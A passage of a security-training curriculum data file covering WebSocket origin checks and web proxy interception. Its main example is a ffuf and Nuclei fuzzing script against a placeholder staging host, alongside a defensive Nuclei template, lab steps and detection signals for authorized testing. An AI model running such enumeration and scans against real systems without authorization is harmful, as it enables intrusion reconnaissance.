          "Spikes in RFC 6455 close codes `1008` (Policy Violation), `1009` (Message Too Big), or `4401`/`4403` disconnects per user indicating frame fuzzing, oversized payloads, or channel BOLA attempts.",
      },
      {
        source: "Connection & session lifecycle metrics",
        signal:
          "Open WebSocket sessions emitting frames after session logout/revocation or exceeding per-connection frame-rate ceilings.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Complete PortSwigger WebSockets labs (XSS via WebSocket, Origin/IP-spoof filter bypass, and Cross-Site WebSocket Hijacking), then verify origin and per-frame checks against a local Node `ws` server.",
      tools: ["Burp Suite WebSockets History", "websocat", "wscat", "HTML PoC"],
      verificationSteps: [
        "Intercept a WebSocket handshake in Burp and replay it with `Origin: https://evil.example` and `Origin: null`; verify HTTP 403 rejection.",
        "Verify a single-use handshake ticket fails with HTTP 401 if replayed on a second upgrade request.",
        "Send malformed JSON and unauthorized channel subscription frames through Burp WebSocket Repeater and confirm per-message rejection with close code `1008`.",
        "Revoke the lab user's session while a `localhost` WebSocket stays open, transmit another frame, and confirm immediate closure with code `4401`.",
      ],
    },
    relatedIds: [6, 9, 10, 12, 24],
  },
  {
    id: 30,
    slug: "30-web-proxy-interception-automated-fuzzing",
    stageId: 1,
    title: "Web Proxy Interception & Automated Web Fuzzing",
    type: "Offensive",
    difficulty: "Foundation",
    summary:
      "Using intercepting proxies (Burp Suite, OWASP ZAP) and fuzzers (ffuf, Nuclei) to inspect raw HTTP traffic, discover hidden endpoints/parameters, and test access control bypasses (e.g., Autorize).",
    mentalModel:
      "Browser developer tools hide raw protocol details, auto-follow redirects, and block tampering with restricted headers or malformed HTTP framing. Placing a local MITM intercepting proxy between the client and server gives full control over every byte of requests and responses, while deterministic fuzzers replace manual guesswork with structured wordlist enumeration for hidden routes, parameters, and virtual hosts. Effective testers combine automated discovery (ffuf, Nuclei) with contextual human proxy inspection (Burp Repeater, Autorize) because scanners cannot infer multi-step business logic or tenant boundaries on their own.",
    standards: [
      "OWASP Web Security Testing Guide (WSTG v4.2+)",
      "OWASP ASVS 5.0 Verification Methodology",
      "PTES Penetration Testing Execution Standard",
    ],
    subtopics: [
      {
        title: "Intercepting Proxy Architecture & TLS Inspection",
        explanation:
          "Burp Suite and OWASP ZAP act as local TLS-terminating proxies using a trusted root CA installed in the test browser or emulator. Setting proxy scope filters removes noisy third-party telemetry and records clean site maps, WebSocket frames, and API schemas.",
        keyMechanism:
          "Route traffic through 127.0.0.1:8080, install the proxy CA in an isolated browser profile, and lock Target Scope to authorized domains.",
      },
      {
        title: "Content, Parameter & VHost Fuzzing with ffuf",
        explanation:
          "Tools like ffuf probe unlinked directories, backup files (.env, .git, .bak), hidden query/JSON parameters, and virtual hosts by substituting FUZZ markers at high concurrency while filtering out noise via status code, line count, or word count.",
        keyMechanism:
          "Calibrate baseline soft-404 lengths/words first and filter dynamic noise with -fs / -fw / -fl or -ac auto-calibration.",
      },
      {
        title: "Template-Driven Vulnerability Scanning with Nuclei",
        explanation:
          "Nuclei executes declarative YAML templates describing exact HTTP requests, matchers, and extractors for known CVEs, exposed panels, misconfigured S3 buckets, and OAST blind callbacks via interactsh.",
        keyMechanism:
          "Run curated severity/tag-scoped Nuclei templates with rate limits rather than noisy unthrottled full scans.",
      },
      {
        title: "Continuous Access Control Auditing with Autorize",
        explanation:
          "BOLA and BFLA flaws rarely appear in single-request fuzzers. Proxy extensions like Burp Autorize passively replay every request intercepted during a privileged walkthrough using an unprivileged user's session cookie or JWT, flagging any endpoint that still returns identical data.",
        keyMechanism:
          "Compare response length and status codes across High-Priv, Low-Priv (same/cross-tenant), and Unauthenticated sessions simultaneously.",
      },
    ],
    practicalExample: {
      title: "Auto-Calibrated ffuf Parameter/Route Discovery and Scoped Nuclei Verification",
      scenario:
        "During an authorized web assessment, an engineer maps hidden API endpoints and tests whether a newly discovered debug parameter exposes internal state without tripping WAF soft-404 false positives.",
      vulnerableOrAttack: {
        language: "bash",
        filename: "fuzz-workflow.sh",
        code: `# 1. Route discovery with auto-calibration (-ac) to filter dynamic soft-404s,
#    rate-limited (-rate 50) and routed through Burp proxy (-x) for full audit logging
ffuf -u https://staging.target.example/api/FUZZ \\
  -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt \\
  -ac -rate 50 -mc 200,201,204,301,302,401,403,405 \\
  -x http://127.0.0.1:8080

# 2. Virtual host enumeration using Host header FUZZ marker
ffuf -u https://staging.target.example/ \\
  -H "Host: FUZZ.target.example" \\
  -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt \\
  -ac -rate 50

# 3. Scoped Nuclei scan targeting exposed configs and misconfigurations with rate cap
nuclei -u https://staging.target.example \\
  -tags exposure,misconfig,cve -severity medium,high,critical \\
  -rl 30 -c 10 -proxy http://127.0.0.1:8080`,
        annotation:
          "Demonstrates disciplined fuzzing: auto-calibrated baseline filtering (-ac), explicit rate ceilings (-rate / -rl), and proxy logging into Burp/ZAP for verification.",
      },
      hardenedOrDefense: {
        language: "yaml",
        filename: "nuclei-custom-check.yaml",
        code: `id: custom-exposed-actuator-or-env

info:
  name: Sensitive Environment or Actuator Exposure Check
  author: appsec-team
  severity: high
  description: Verifies CI/staging deployments do not expose Spring Actuator or .env secrets.

http:
  - method: GET
    path:
      - "{{BaseURL}}/.env"
      - "{{BaseURL}}/actuator/env"
      - "{{BaseURL}}/actuator/heapdump"
    stop-at-first-match: false
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200
      - type: word
        words:
          - "DB_PASSWORD"
          - "AWS_SECRET_ACCESS_KEY"
          - "propertySources"
          - "JAVA PROFILE"
        condition: or`,
        annotation:
          "Example defensive CI/CD verification template: asserts staging builds never leak .env, Spring Actuator env, or binary HPROF heapdump endpoints before production release.",
      },
      walkthrough: [
        "Routing `ffuf` and `nuclei` through `127.0.0.1:8080` records every discovered endpoint and response inside Burp Target/HTTP History for manual follow-up.",
        "The `-ac` flag probes random non-existent paths first to learn the server's dynamic 404 word/size baseline, filtering out soft-404 false positives.",
        "Encoding organizational regression checks as custom Nuclei YAML templates lets AppSec teams run automated staging checks in CI, including the `JAVA PROFILE` header matcher so binary `/actuator/heapdump` responses do not cause false negatives.",
        "Pair proxy history with Burp Autorize (or ZAP Access Control) replaying captured routes under a lower-privileged session to catch BOLA/BFLA flaws that unauthenticated fuzzers miss.",
      ],
    },
    caveats: [
      {
        title: "Scope Drift & Unintended Third-Party Scanning",
        detail:
          "Always enforce strict proxy scope rules and disable active scanning outside explicitly authorized targets; following redirects or OAuth links blindly can hit external SaaS providers.",
      },
      {
        title: "Automated Fuzzers Miss Multi-Step State & CSRF Flows",
        detail:
          "If an endpoint requires a fresh CSRF token, anti-replay nonce, or step-1 cart state, raw ffuf requests hit 403/400 on every attempt unless wrapped in session-handling macros.",
      },
      {
        title: "Aggressive Concurrency Triggers WAF Bans or Outages",
        detail:
          "Unthrottled ffuf/Nuclei runs against stateful endpoints (search, PDF export, email triggers) can exhaust database pools or spam users; always set explicit -rate / -rl flags.",
      },
    ],
    edgeCases: [
      {
        title: "HTTP/2 ALPN & Mobile TLS Pinning Interception Failures",
        scenario:
          "Mobile apps or gRPC clients pin leaf certificates or require HTTP/2 ALPN, causing proxy interception to drop connections silently.",
        mitigation:
          "Enable HTTP/2 support in Burp/ZAP proxy listeners, test on non-production debug builds or Frida-unpinned emulators during authorized mobile assessments.",
      },
      {
        title: "Soft-404 and Dynamic Timestamp Skewing Wordlist Calibration",
        scenario:
          "A catch-all SPA returns HTTP 200 with a dynamic request ID or timestamp in HTML, changing Content-Length on every 404 response and breaking static `-fs` size filters.",
        mitigation:
          "Use word count (`-fw`), line count (`-fl`), or regex (`-fr`) filtering in ffuf rather than raw byte size (`-fs`) when responses contain dynamic IDs.",
      },
      {
        title: "Mid-Scan WAF Throttling Corrupting Auto-Calibration",
        scenario:
          "After 200 probes, an edge WAF starts returning HTTP 429 or a CAPTCHA interstitial whose size differs from the initial 404 calibration, causing `ffuf -ac` to emit false hits or drop real endpoints silently.",
        mitigation:
          "Combine explicit `-rate` limits with `-sf` (stop on >95% spurious errors) or `-sa` (stop on all error spikes including 403/429), and coordinate authorized staging allowlists.",
      },
    ],
    detection: [
      {
        source: "WAF / reverse proxy access logs",
        signal:
          "High 404/403 ratio (>80% over 1 minute) from a single client IP or ASN probing wordlist paths (`.env`, `.git`, `/actuator`, `/swagger`) or rotating `Host` headers against one origin.",
      },
      {
        source: "Bot / TLS fingerprinting telemetry",
        signal:
          "Automated JA4 fingerprints or default tool User-Agents (`Fuzz Faster U Fool`, `Nuclei`, `Go-http-client`) hitting unlinked paths outside scheduled AppSec windows.",
      },
      {
        source: "CI/CD pipeline security logs",
        signal:
          "Custom Nuclei template matches (`custom-exposed-actuator-or-env`) or unexpected newly exposed routes detected during pre-release staging verification gates.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Configure Burp Suite Community or OWASP ZAP with FoxyProxy, run calibrated ffuf endpoint and parameter discovery against a local OWASP Juice Shop container, and run Autorize across two accounts.",
      tools: ["Burp Suite Community", "OWASP ZAP", "ffuf", "Nuclei"],
      verificationSteps: [
        "Intercept and modify a request in Burp/ZAP Repeater, confirming TLS traffic from the browser routes cleanly through `127.0.0.1:8080`.",
        "Run `ffuf` with `-ac` against a local lab and discover at least two unlinked API routes or backup paths with zero soft-404 noise.",
        "Execute custom Nuclei verification templates in CI against a local test target and confirm automated detection of intentional misconfigurations.",
        "Configure Burp Autorize (or ZAP Access Control) with a second low-privilege lab account, replay authenticated traffic from proxy history, and confirm privileged endpoints return HTTP 403/404.",
      ],
    },
    relatedIds: [12, 20, 24, 82],
  },
];
